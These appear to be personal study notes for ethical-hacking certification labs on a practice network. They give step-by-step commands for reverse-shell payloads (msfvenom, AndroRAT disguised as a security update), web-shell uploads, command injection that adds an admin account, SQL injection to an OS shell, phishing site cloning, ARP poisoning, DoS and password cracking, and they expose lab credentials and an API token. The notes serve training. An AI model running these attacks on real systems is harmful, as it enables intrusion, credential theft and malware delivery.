Click on … below File
Upload malicious file and check Start Up, Mutex, Disable UAC and click Encrypt
File is less likely to be detected but functioned the same

Create a trojan server using Theef RAT Trojan
Login to Windows Server 2022 (target machine)
Run Server210.exe in Theef folder
Login to Windows 11 (attacker)
Run Client210.exe in Theef folder
Key in target machine IP address and click connect
Click on PC icon (from here, can see info such as PC details, OS info, network etc)
Click on keys icon (from here can run various operations such as capture screen, task manager etc)

Lab 2: Infect the Target System using a Virus
Create a virus using the JPS virus maker tool and infect the target system
Login to Windows 11
Open jps.exe in JPS Virus Maker folder
Check Auto Startup and other virus you want embedded
Radio button is selected to None
Click on right arrow
Check the change password and change computer name
Select enable convert to worm
Click Create Virus
Send virus package to victim
(at this stage, victim opens the file and finds that the machine is compromised

Lab 3: Perform Static Malware Analysis
Perform a strings search using bintext
Login to windows 11
Open bintext.exe
Check advanced view and select malicious file to inspect, click go

Identify packaging and obfuscation methods using PEid
Login to windows 11
Open PEid.exe
Choose file to open, click open
As soon as you click open, analysis is done

Analyze ELF exe using Detect It Easy DIE
Login to windows 11
Open die.exe
Click … beside file name, choose file to open
As soon as you click open, analysis is done
Click on File Info (info such as MD5, SHA1, size, entry point, entropy etc)
Click on hash (hash info)

Find the portable executable info of a malware exe using PE Explorer
Login to windows 11
Open PE.Explorer_set.exe and install the program
Click on File > Open File and select file
Upon opening, info such as Address of Entry Point and Headers Info is shown

Identify file dependencies using Dependency Walker
Login to windows 11
Open depends.exe
Click on File > Open File and select file
Collapse the fields in left pane, click on specific DLL for details

Perform malware disassembly using Ghidra
Login to windows 11
Open GhidraRun.bat
Click File > New Project > Non-shared project > Enter name
Click File > import file > select malicious file
Upon completion, results summary will be shown. Close
Click on malicious file and analyze it now > click analyze
On the left pane, details will be shown such as symbol tree


Lab 4: Perform Dynamic Malware Analysis

8. Sniffing
Lab 1: Perform Active Sniffing
Perform MAC flooding using macof
Log into to ParrotOS
Click applications > open wireshark
Double click on available interface (e.g. eth0)
Open the MATE terminal
Type sudo su
Type cd
Type macof -i eht0 -n 10 (-n no of packets to be sent)
Macof will sends random pakcets to all machines

Perform a DHCP starvation attack using Yersinia
Log into to ParrotOS
Click applications > open wireshark
Open the MATE terminal
Type sudo su
Type cd
Type yersinia -I
Press h to remove notification window, press H again for list of commands
Press F2 to enter DHCP mode
Press x to list attack options
Press 1 to start DHCP starvation attack
Press q to stop attack
In wireshark, click on DHCP packer, info will be listed in Ethernet II

Perform ARP poisoning using arpspoof
Log into to ParrotOS
Click applications > open wireshark
Open the MATE terminal
Type sudo su
Type cd
Type arpspoof -i [target IP add] [access point IP add]
Press ctrl-z to stop attack
Note: under source, there is machine name, beside it is the MAC address

Perform Man in the middle attack using Cain and Abel
Login to Windows Server 2019
Open cain
Click on configure at toolbar, sniffer > make sure IP address = machine’s, click OK
Click start/stop sniffer (2nd icon from right at top bar, gear icon)
Click sniffer tab
Click + icon > MAC address scanner > all hosts in my subnet > all tests > OK
Cain will sniff for MAC addresses
Click APR tab at bottom, click top half of the panel, then click + icon > New ARP poison routing
To monior traffic between 2 machines, select the IP address > click ok
Click start/stop ARP (nuclear sign) > Status of idle will change to poisoning
Switch to Server 2022
Type cmd
Type ftp 10.10.1.11 > key in username and password
Switch back to Windows Server 2019
Click on passwords tab > FTP > sniffed credentials is shown

Spoof a MAC address using TMAC 
Login to Windows 11
Open TMAC > click NO to pop-up
Choose interface to be spoofed eg Ethernet
Under the information, note the original MAC address
Click on random MAC address > change now
To restore original, click restore original

Spoof a MAC address of Linux machine using macchanger
Log into to ParrotOS
Open the MATE terminal
Type sudo su
Type cd
Type ifconfig eth0 down (turn off interface)
Type macchanger -s eth0 (show MAC address)
Type macchanger -a eth0 (assign random vendor MAC address)
Type macchanger -r eth0 (assign random interface MAC address)
Type ifconfig eth0 up (turn on interface)

Lab 2: Perform Network Sniffing using Various Sniffing Tools
Perform password sniffing using wireshark
Login Windows Server 2019
Open wireshark > select interface 
Press stop capturing packers (after credentials is keyed in by victim)
Click on File > Save as
In the apply a display filter field, type http.request.method == POST
Select packet
Click Edit > Find Packet…
Change Display filter to String, search type pwd
Change packet list to packet details
Click narrow and wide
Click Find
Expand the Hypertext Transfer Protocol to find username and password in plain text
-----
Login to Windows Server 2019
RDP to 10.10.1.11 > credentials: Jason & qwerty 
RDP to Windows 11 (target)
Click Control Panel > System and Security > Windows tool > services
Start services for Remote packet capture protocol v.0
Close RDP
Open wireshark
Click on capture tab > options > manage interfaces > remote interfaces > + icon
In the host: [target IP address], port: 2002
In the authentication: Jason, qwerty > click ok

Lab 3: Detect Networking Sniffing
Detech ARP poisoning and Promiscuous mode in a switch-based network
Login to Windows Server 2019
Open cain
Click Configure > sniff tab
Make sure adapter is the IP address of the machine selected > click ok
Click on start/stop sniffer (2nd icon from left)
Click sniffer tab > click + icon 
Type range as 10.10.1.1 to 10.10.1.30 > all tests > ok
Click ARP tab at bottom
Click on top half of the pane > click + icon > choose which IP connection to monitor > ok
Click on start/stop ARP (nuclear icon)
Open wireshark
Click edit > preferences > expand protocols node > select ARP/RARP option
Click detect ARP request storm and duplicate IP address config > click OK
Double click adapter associated
Stop capturing 
Click analyze > expert information

9. Social Engineering
Lab 1: Perform Social Engineering using Various Techniques
Log on to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd social-engineer-toolkit
Type ./setoolkit
Type 1 > 2 > 3 > 2
Type IP address of local machine
Type website URL
(After cloning, send IP address of host machine via email phishing to trick victim into clicking)
When user key in username and password in fake website, credentials is sent to host machine

10. Denial-of-Service
Lab 1: Perform DoS and DDoS attacks using various techniques
Perform a DoS attack (SYN flooding) using Metasploit
Log on to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd 
Type nmap -p 21 [target IP address] (determine if port 21 is open)
Type msfconsole
Type use auxiliary/dos/tcp/synflood
Type set RHOST [target IP address]
Type set RPORT 21
Type set SHOST [spoof IP address]
Type exploit

11. Session Hijacking
12. Evading IDS, Firewalls and Honeypots
Lab 1: Perform intrusion detection using various tools

Lab 2: Evade Firewalls using various evasion techniques
Bypass windows firewall using Nmap evasion techniques
(Configure to Windows to block Parrot)
Login to Windows 11
Turn on firewall
Click on firewall advanced settings
Click on Inbound Rules > new rule > custom > next > next
In the scope section, choose these IP addresses > add > IP address to block > next
In the action section, choose block the connection > next > Name > Finish
Switch to ParrotOS
Click the MATE terminal
Type sudo su
Type cd
Type nmap 10.10.1.11 (basic scan on target IP)
Type nmap -sS 10.10.1.11
Type nmap -T4 -A 10.10.1.11
Type nmap -sP 10.10.1.0/24 (sweep of live machine)
Type nmap -sI 10.10.1.22 10.10.1.11

Bypass Firewall through Windows BITSAdmin (transfer file)
Login to Windows Server 2019
Turn on firewall
Switch to ParrotOS
Click the MATE terminal
Type sudo su
Type msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=444 -f exe > /home/attacker/Exploit.exe
 
Type service apache2 start
Switch to Server 2019
Open powershell
Type bitsadmin /transfer Exploit.exe http://10.10.1.13/share/Exploit.exe c:\Exploit.exe
File is transfered to C drive

13. Hacking Web Servers
Lab 1: Footprint the web server
Information gathering using ghost eye
Switch to ParrotOS
Click the MATE terminal
Type sudo su
Type cd ghost_eye
Type pip3 install -r requirements.txt
Type python3 ghost_eye.py
Type 3 (for whois)
Type 2 (for DNS lookup)
Type 6 (for clickjacking)

Footprint a web server using httprecon tool
Login to Windows 11
Open httprecon.exe, Run as Admin
State url and click analyze
Look at the various tab for info

Footprint a web server using ID server
Login to Windows 11
Run idserve.exe
Key in URL in Server Query, click query the server
Look at the details for info

Footprint a webserver using netcat and telnet
Login to Parrot
Click MATE terminal
Type sudo su
Type nc -vv [www.moviescope.com](http://www.moviescope.com/) 80
Type GET / HTTP/1.0 (perform banner grabbing)
Type clear
Type telnet [www.moviescope.com](http://www.moviescope.com/) 80
Type GET / HTTP/1.0

Enumerate web server information using Nmap Scripting Engine 
Login to Parrot
Click MATE terminal
Type sudo su
Type nmap -sV –script=http-enum [target website] (show service and ports)
Type nmap –script hostmap-bfk -script-args hostmap-bfk.prefix=hostmap [target website] 
Type nmap –script http-trace -d [target website]
Type nmap -p80 –script http-waf-detect www [target website]

Uniscan Web Server fingerprinting in Parrot
Login to Windows Server 2022
Launch wamperserver64, make sure icon is screen
Switch to ParrotOS
Click Mate Terminal
Type sudo su
Type uniscan -h
Type uniscan -u http://10.10.1.22:8080/CEH -q (IP of the Windows Server 2022 machine)
(-u provide target -q scan directories) -takes about 5 mins
Type uniscan -u http://10.10.1.22:8080/CEH -we 
Type uniscan -u http://10.10.1.22:8080/CEH -d (dynamic scanning)
Click Places > Home folder
Click File System > usr > share > uniscan > report
Click on 10.10.1.22.html
Scan report is ready

Lab 2: Perform a Web Server Attack
Crack FTP credentials using a dictionary attack
(Assuming that you know target machine has FTP running)
Click the mate terminal
Type sudo su
Type nmap -p 21 [target IP address]
Type ftp [target IP address]
Credentials failed manually, using THC Hydra to dictionary attack
Copy wordlist folder to desktop
Type hydra -L /home/attacker/Desktop/wordlist/Username.txt -P /home/attacker/Desktop/wordlist/Password.txt ftp://[target/ IP address]
 
Type ftp [target IP address]
Login with the credentials 
Type mkdir Hacked
Switch to Windows 11
Go to C drive > FTP

14. Hacking Web Applications
Lab 1: Footprint the Web Infrastructure
Perform web application reconnaissance using Nmap and Telnet
Login to Parrot
Perform whois, DNS interrogation prior to this, now we are doing port scanning
Type sudo su
Type nmap -T4 -A -v [target URL] (can see NetBIOS, DNS, MAC, OS and other info)
Type telnet [target URL] 80 (establish telnet connection)
Type GET / HTTP/1.0 and enter 2 times
Document all required info

Perform web application recon using WhatWeb
Login to Parrot
Click on MATE terminal
Type sudo su
Type cd
Type whatweb [target URL] (show website infrastructure)
Type whatweb -v [target URL]
Type whatweb –log-verbose=Moviescope_Report [www.moviescope.com](http://www.moviescope.com/)
Type pluma Moviescope_Report

Perform web spidering using OWASP ZAP
Login to Parrot
Click on MATE terminal
Type sudo su
Type cd
Type zaproxy
Click No I don’t want and click start
Click on Automated Scan
Key in target URL in URL to attack then click Attack button
Click on Spider tab to see the various URL
See the alerts tab for vulnerabilities found

Detect load balances using various tools
Login to Parrot
Click on MATE terminal
Type sudo su
Type cd
Type dig [www.yahoo.com](http://www.yahoo.com/)
Type lbd yahoo.com

Identify web server directories using various tools
Login to Parrot
Click on MATE terminal
Type sudo su
Type cd
Type nmap -sV –script=http-enum [target URL] (show ports and services)
Type gobuster dir -u [target url] -w /home/attacker.Desktop/common.txt (Wordlist for brute force)
Click on new MATE terminal
Type sudo su
Type cd dirsearch/
Type python3 dirsearch.py -u http://www.moviescope.com/ (list directory of website)
Type python3 dirsearch.py -u http://www.moviescope.com/ -e aspx (brute force file extension)
Type python3 dirsearch.py -u http://www.moviescope.com/ -x 403 (brute force exclude 403)

Identify clickjacking vulnerability using ClickjackPoc
Login to Parrot
Click on MATE terminal
Type sudo su
Type cd ClickjackPoc/
Type echo http://www.moviescope.com/ | tee domain.txt (create file)
Type python3 clickJackPoc.py -f domain.txt
Click on Home Folder > ClickjackPoc > Open moviescope with Firefox
Show website is vulnerable or not

Lab 2: Perform Web Application Attacks
Perform a brute force attack using BurpSuite
Login to Parrot
Click on Firefox, go to target Wordpress website login page
Click on menu > preferences 
Search for proxy > network settings
Select manual proxy config > http proxy: 127.0.0.1 port:8080
Check the also use this proxy for FTP and HTTPS setting > click ok
Open burpsuite
Select temporary project > next > Use burp default > start burp
Click proxy tab
Go back to Wordpress, key in random credentials
Go back to burpsuite, observe that the random credentials is captured
Right click on the screen > send to intruder
Click on intruder tab > click on positions tab > click on clear $ button
Change attack type to Cluster bomb
Select the admin and password value and click on Add $
Go to intruder > payloads tab
Select payload set as 1, payload type as Simple list
In simple list, load wordlist1
Select payload set as 2, load wordlist2
Click on start attack
Upon completion, check on Response tab for the outlier
Go to proxy tab, turn off intercept
Go to browser, go to settings and switch of proxy
Reload login page and log in with hacked credentials

Identify XSS vulnerabilities in web app using PwnXSS
Login to Parrot
Click on MATE terminal
Type cd PwnXSS
Type python3 pwnxss.py -u [target URL eg http://testphp.vulnweb.com/]
Copy any Query (GET) link into web browser

Exploit parameter tampering and XSS in web applications
Login to Windows 11
Go to [www.moviescope.com](http://www.moviescope.com/), login as steve/password
Go to profile and change id no in URL to change profile
Go to contacts and type <script>alert(“You are hacked.”)</script>

Perform CSRF attack
Login to Windows Server 2022
Run wampserver
Go to firefox, type http://10.10.1.22:8080/CEH/wp-login.php?, login admin/qwerty@123
Make sure leenk.me is installed in plugins tab on the left
Go to leenkme module and select social network > facebook settings > msg settings: write something
Switch to parrot
WPScan: user1/mnfwt.droid/Janice90 token: eo1WR2iwFvMi3ncQCuNtb2ErZP3p3sd9mdja4mtJeag
Login to Parrot
Click on MATE terminal
Type sudo su
Type cd
Type wpscan –api-token [api token] –url http://10.10.1.22:8080/CEH --plugins-detection aggressive --enumerate vp
After completing scan, check out plugin reports: leekme is vulnerable
Click Places > Desktop > copy security_script
Go to Places > Network > Ctrl+L > smb://10.10.1.11 > Admin/Pa$$w0rd
Go to CEH Tools folder > Module 14 > paste
Go to Windows Server 2022
Copy security_script from folder to desktop, open with Firefox > click OK
You will noticed text is changed

Enumerate and hack a web app using WPScan and Metasploit
Make sure wampserver is running on Windows Server 2022
Login to Parrot
Click on MATE terminal
Type sudo su
Type cd
Type wpscan –api-token [api token] –url http://10.10.1.22:8080/CEH enumerate u (username)
Scroll down to user identified sections (usernames found!)
Type service postgresql start
Type msfconsole
Type use auxiliary/scanner/http/wordpress_login_enum
Type show options
 
Type set PASS_FILE /home/attacker/Desktop/CEHv12 Module 14 Hacking Web Applications/Wordlist/password.txt
Type set RHOSTS 10.10.1.22
Type set RPORT 8080
Type set TARGETURI http://10.10.1.22:8080/CEH
Type set USERNAME admin
Checkout for SUCCESSFUL login for a match

Exploit a remote command execution vulnerability to compromise a target web server
Login to Windows 11
Open firefox, type http://10.10.1.22:8080/dvwa/login.php > gordonb/abc123
Click on command injection
Key in 10.10.1.22 and press submit
Click on DVWA Security > change to Low 
Click on command injection
Key in | hostname (show that security is indeed low)
Key in | whoami
Key in | tasklist
Key in | Taskkill /PID [Process ID value of the desired process] /F
Key in | dir C:\
Key in | net user (user account)
Key in | net user Test /Add
Key in | net localgroup Administrators Test /Add
Key in | net user Test
RDP to 10.10.1.22 > test/nil
You are in!

Exploit a file upload vulnerability at different security levels
(make sure wamp is runner on Windows Server 2022)
Login to Parrot
Click on Mate Terminal
Type sudo su
Type cd
Type msfvenom -p php/meterpreter/reverse_tcp LHOST=[local IP address] LPORT=4444 -f raw
Raw code is generated, copy the text from /* to die();
Type cd /home/attacker/Desktop
Type pluma upload.php
Paste text into pluma, then Ctrl-S
Open firefox, go to http://10.10.1.22:8080/dvwa/login.php, login admin/password
Go to DVWA Security and change to low, click submit
Click on File Upload > Browse > Desktop > upload.php > Upload
Launch MATE terminal 
Type sudo su
Type cd
Type msfconsole
Type use exploit/multi/handler
Type set payload php/meterpreter/reverse_tcp
Type set LHOST 10.10.1.13
Type set LPORT 4444
Type run
Switch back to Firefox, open new tab: http://10.10.1.22:8080/dvwa/hackable/uploads/upload.php
Connection established to victim system!
Type sysinfo (machine name, OS)
Close all open windows
Launch mate terminal
Type sudo su
Type cd
Type msfvenom -p php/meterpreter/reverse_tcp LHOST=[local IP address] LPORT=3333 -f raw
Raw code is generated, copy the text from /* to die();
Type cd /home/attacker/Desktop
Type pluma medium.php.jpg
Paste text into pluma, then Ctrl-S
Open firefox, go to http://10.10.1.22:8080/dvwa/login.php, login admin/password
Go to DVWA Security and change to medium, click submit
Click on File Upload > Browse > Desktop > medium.php.jpg > STOP and do next step
Click on Firefox preference > search proxy > Settings > Manual: 127.0.0.1 and 8080 > Check also use this > OK
Launch burpsuite > temp project > Use burp default > Start burp > Click proxy tab > Intercept is on
Go back to DVWA and click Upload
Go back to Burpsuite, change filename to medium.php and click on Forward
Turn interception off
Go back to firefox to switch off proxy
Launch mate terminal
Type sudo su
Type cd
Type msfconsole
Type use exploit/multi/handler
Type set payload php/meterpreter/reverse_tcp
Type set LHOST 10.10.1.13
Type set LPORT 3333
Type run
Switch back to firefox, open: http://10.10.1.22:8080/dvwa/hackable/uploads/medium.php
Type sysinfo
Close all window
Launch mate terminal
Type sudo su
Type cd
Type msfvenom -p php/meterpreter/reverse_tcp LHOST=[IP Address of Host Machine] LPORT=2222 -f raw
Copy raw code
Type cd /home/attacker/Desktop
Type pluma high.jpeg, paste > type GIF98 in line 1 > save
Open firefox > http://10.10.1.22:8080/dvwa/login.php > admin/password
Click DVWA security > High > submit
Click file upload > Browse > high.jpg > Upload
Click on command injection > type |copy C:\wamp64\www\DVWA\hackable\uploads\high.jpeg C:\wamp64\www\DVWA\hackable\uploads\shell.php > submit
Launch mate terminal
Type sudo su
Type cd
Type msfconsole
Type use exploit/multi/handler
Type set payload php/meterpreter/reverse_tcp
Type set LHOST 10.10.1.13
Type set LPORT 2222
Type run
Go to firefox > http://10.10.1.22:8080/dvwa/hackable/uploads/shell.php
Switch back to terminal, type sysinfo
Done

15. SQL Injection
Lab 1: Perform SQL Injection Attacks
Perform an SQL injection attack on an MSSQL database
Login to Windows 11
Open firefox, go to [www.goodshopping.com](http://www.goodshopping.com/)
Click login
In username, type blah’ or 1=1 –
Click logout
Switch to Windows Server 2019
Open Microsoft SQL Server Management Studio 18 > click connect
Expand Database > goodshopping > tables > dbo.login > Select Top 1000 rows
Switch back to Windows 11
Click login, in username key blah';insert into login values ('john','apple123'); --
Login with new credentials
Click logout
Switch to Windows Server 2019
Open Microsoft SQL Server Management Studio 18 > click connect
Expand Database > goodshopping > tables > dbo.login > Select Top 1000 rows
Switch back to Windows 11
Click login, in username key blah';create database mydatabase; --
Switch to Windows Server 2019
Disconnect from server, and reconnect
Expand the databases, mydatabase is created
Switch back to Windows 11
Click login, in username key blah’;exec master..xp_cmdshell ‘ping [www.certifiedhacker.com](http://www.certifiedhacker.com/) -l 65000 -t’; --
Switch to Windows Server 2019
Open task manager > more details > ping.exe is running

Perform an SQL injection attack against MSSQl to extract databases using sqlmap
Login to ParrotOS
Open firefox > [www.moviescope.com](http://www.moviescope.com/) > sam/test
Click on view profile > right click > inspect element
Click on console tab > type document.cookie > enter > copy the value
Open mate terminal
Type sudo su
Type sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value that you copied in Step 8]" –dbs > press Y (extract database info of website)
Type sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value which you have copied in Step 8]" -D moviescope –tables (database tables shown)
Type sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value which you have copied in Step 8]" -D moviescope -T User_Login –dump (login details shown!)
Type sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value which you have copied in Step 8]" --os-shell > Press Y
Type hostname > press Y (machine name)
Type TASKLIST > press Y (running programs)

Lab 2: Detect SQL Injection Vulnerabilities using Various SQL Injection Detection Tools
Detect SQL injection vulnerabilities using DSSS
Login to ParrotOS
Click Mate Terminal
Type sudo su
Type cd DSSS
Type python3 dsss.py
Open firefox > [www.moviescope.com](http://www.moviescope.com/) > Login > sam/test
Click on view profile > right click > inspect element
Click on console tab > type document.cookie > enter > copy the value
Switch back to terminal, type python3 dsss.py -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value which you have copied in Step 11]"
Click on the vulnerable link (all available user accounts appear in webpage)

Detect SQL injection vulnerabilities using OWASP ZAP
Login to Windows Server 2019
Open zap 2.11.1 > No I don’t want to persist > start > automated scan
Type [www.moviescope.com](http://www.moviescope.com/) > attack
After scan complete, click on Alerts > SQL injection > click on the vulnerable link
Vulnerabilities info is shown

16. Hacking Wireless Networks
Lab 1: Perform Wireless Traffic Analysis
Wifi Packet Analysis using Wireshark
Login to Windows 11
Open wireshark > File > open > select cap file

Lab 2: Perform Wireless Attacks
Crack a WEP network using Aircrack-ng
Login to ParrotOS
Click on places > desktop > CEH mod 16 folder > copy and paste wordlist and Sample capture to desktop
Click on Mate terminal
Type sudo su
Type aircrack-ng '/home/attacker/Desktop/Sample Captures/WEPcrack-01.cap'
Key found!

Crack a WPA2 network using Aircrack-ng
Login to ParrotOS
Type aircrack-ng -a2 -b [Target BSSID] -w /home/attacker/Desktop/Wordlist/password.txt '/home/attacker/Desktop/Sample Captures/WPA2crack-01.cap'
Password shown!

17. Hacking Mobile Platforms
Lab 1: Hack Android Devices
Hack an android device by creating binary payloads using parrot security
Login to Parrot OS
Click on mate terminal
Type sudo su
Type cd
Type service postgresql start
Type msfvenom -p android/meterpreter/reverse_tcp --platform android -a dalvik LHOST=10.10.1.13 R > Desktop/Backdoor.apk
Now share Backdoor.apk to target
 
Type cp /root/Desktop/Backdoor.apk /var/www/html/share/
Type msfconsole
Type use exploit/multi/handler
Type set payload android/meterpreter/reverse_tcp
Type set LHOST 10.10.1.13
Type show options
Type exploit -j -z
Switch to Android
Click on chrome > http://10.10.1.13/share > Install apk and open program
Switch back to Parrot
Type sessions -I 1
Type sysinfo
Type ipconfig
Type pwd
Type cd /sdcard
Type ps (see running processes)
Switch back to Android
Click on MainActivity app > long click > App info > Uninstall 

Exploit the android platform through ADB using PhoneSploit
Login to ParrosOS
Click on Mate terminal
Type sudo su
Type cd PhoneSploit
Type python3 -m pip install colorama
Type python3 phonesploit.py
Type 3 > Enter phone IP address
Type 4 > enter phone IP address as name
Type pwd
Type ls
Type cd sdcard
Type ls
Type cd download
Type exit
Type 7 > enter phone IP as name
Type /home/attacker/Desktop
Type 15 > enter phone IP as name
Type com.android.calculator2
Type 18 > enter phone IP as name 
Show phone Mac/Inet info
Type 21 > enter phone IP as name
Show phone IP address

Hack an Android Device by creating APK file using AndroRAT
Login to ParrotOS
Type sudo su
Type cd AndroRAT
Type python3 androRAT.py --build -i 10.10.1.13 -p 4444 -o SecurityUpdate.apk
Type cp /home/attacker/AndroRAT/SecurityUpdate.apk /var/www/html/share/
Type python3 androRAT.py --shell -i 0.0.0.0 -p 4444
Switch to Android
Open chrome > http://10.10.1.13/share > Install securityupdate.apk and run programme
Switch back to Parrot > connection secured
Type help
Type deviceInfo
Type getMACADdress
Type getSMS inbox

Lab 2: Secure Android Devices using Various Android Security Tools
Login to Android
Go to http://www.sisik.eu/apk-tool
Click on Drop APK or click to select file > select file to scan
Details of codes will be shown

18. IoT and OT Hacking
Lab 1: Perform Footprinting using various footpring techniques
Login to windows 11
Open firefox > [www.whois.com/whois](http://www.whois.com/whois) > [www.oasis-open.org](http://www.oasis-open.org/)
Open new tab > [www.exploit-db.com/google-hacking-database](http://www.exploit-db.com/google-hacking-database) > search SCADA
Open new tab > google “login” intitle:”scada login”
Open new tab > https://account.shodan.io/login > mnfwt.droid/J90
Go to https://www.shodan.io/dashboard > in search type port:1883

Lab 2: Capture and analyze IoT Device Traffic
Capture and analyze IoT Traffic using Wireshark
Login to Windows Server 2019
Install Bevywise IoT MQTTRoute
Launch program
Switch to Windows Server 2022
Install Bevywise IoT Simulator
After install, go to C/Bevywise/IoT simulator/bin > click on runsimulator.bat > Microsoft Edge
Click menu icon > create new network > give a name > Create
Change IP address to 10.10.1.19 (Windows Server IP) > Save > Yes
Click on Add blank device > give a name and device ID > Save
Click on start network (red button)
Once green, click on + icon to create Subscribe command 
Subscribe to command > On Start > Topic: High_temp > Qos: At least once > Save

19. Cloud Computing
Lab 1: Perform S3 Bucket Enumeration using Various S3 Bucket Enumeration Tools
Enumerate S3 Buckets using lazys3
Login to Parrot
Click on mate terminal
Type sudo su
Type cd lazys3-master/
Type ls
Type ruby lazys3.rb
Press ctrl+z to stop script
Type ruby lazys3.rb [company name eg HackerOne]
Press ctrl+z to stop script

Enumerate S3 Buckets using S3Scanner
Login to Parrot
Click on mate terminal
Type sudo su
Type cd S3Scanner
Type pip3 install -r requirements.txt
Type python3 ./s3scanner.py sites.txt
 

20. Cryptography
Lab 1: Encrypt the Information using various Cryptography Tools
Calculate one-way hashes using HashCalc
Login to Windows 11
Open HashCalc
Open file > select hash algo > Calculate

Calculate MD5 hashes using MD5 calculator
Login to Windows 11
Open MD5 Calc
Add files > calculate

Calculate MD5 hashes using HashMyFiles
Login to Windows 11
Open HashMyFiles.exe
Click add folder icon > … icon > point to folder > ok
Click options > hash types to choose algo

Perform file and text message encryption using CryptoForge
Login to Windows 11
Go to cryptoforge folder 
Select text.txt to encrypt, right click > more options > encrypt
Key in password to protect > click ok
To decrypt, key in password
-----
Open crytoforge text
Key in message > Click on encrypt > Save file
To decrypt, click on decrypt and key in password

Encrypt and decrypt data using BCTextEncoder
Login to Windows 11
Open BCTextEncoder.exe
Key in message > click on Encode
To decode, past message in encoded text section > click decode > key in password

Lab 2: Create a Self-signed Certificate
Create and use self-signed certificate
Login to Windows Server 2019
Go to https://goodshopping.com/ > unable to connect
Open IIS manager
Double click on server icon > server certificates > actions > create self-signed certificate
Type name: GoodShopping > Personal > OK
Expand the Sites on left pane > double click GoodShopping > actions > bindings
Click on add… > choose https > host name: [www.goodshopping.com](http://www.goodshopping.com/) > SSL: GoodShopping > OK > Close
Go back to website > now can access https://goodshopping.com/

Lab 4: Perform Disk Encryption
Perform disk encryption using VeraCrypt
Login to Windows 11
Open Veracrypt > create volume > create an encrypted file container > next > select file > Desktop > name: MyVolume > Save > next > volume size: 5mb > next > set password > next > Filesystem: FAT > check Random Pool box > Format > OK > Exit
Select a drive > select files > select veracrypt encrypted folder eg MyVolume > Open
Click mount > key in password 
File appears as virtual drive

Lab 5: Perform cryptanalysis using various cryptanalysis tools
Perform crptanalysis using CrypTool
Login to Windows 11
Open CrypTool
Click on File > New > Key in message
Click on encrypt/decrypt > Symmetric modern > RC2 > Key entry: 05 > encrypt
Click file > Save
To decrypt:
Open cryptool
Click on File > Open > all files > select file > open
Click on encrypt/decrypt > symmetric modern > RC2 > key in key entry > decrypt